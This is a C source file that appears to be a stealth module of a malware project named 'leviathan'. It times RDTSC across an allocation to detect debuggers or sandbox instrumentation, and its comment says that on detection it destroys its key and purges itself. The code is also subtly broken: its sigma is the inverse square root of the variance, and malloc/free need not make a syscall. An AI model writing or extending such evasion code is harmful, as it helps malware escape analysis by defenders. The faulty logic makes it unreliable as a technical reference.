#include "../include/leviathan.h"
/*
 * rdtsc_lockstep.c — measure RDTSC delta across syscalls to detect
 * single-step / sandbox instrumentation. If delta exceeds the host's
 * measured baseline by >3σ, turn the env key into a destructive nonce
 * and self-purge.
 */
static u64 lv_tsc_baseline=0;
static u64 lv_tsc_sigma=100;
void lv_stealth5_rdtsc_calibrate(void){
 u64 samples[64];u64 sum=0;
 for(int i=0;i<64;i++){u64 a=__rdtsc();u64 b=__rdtsc();samples[i]=b-a;sum+=samples[i];}
 u64 mean=sum/64;u64 var=0;
 for(int i=0;i<64;i++){i64 d=samples[i]-mean;var+=d*d;}
 lv_tsc_sigma=(u64)__ull_rsqrt((double)var/64);lv_tsc_baseline=mean;
}
int lv_stealth5_rdtsc_check(void){
 u64 a=__rdtsc();
 /* force a syscall */
 void*stk=malloc(1);free(stk);
 u64 b=__rdtsc();
 u64 delta=b-a;
 if(delta>lv_tsc_baseline+lv_tsc_sigma*3)return 1;/* instrumented */
 return 0;
}
double __ull_rsqrt(double x){return 1.0/__sqrt(x);}
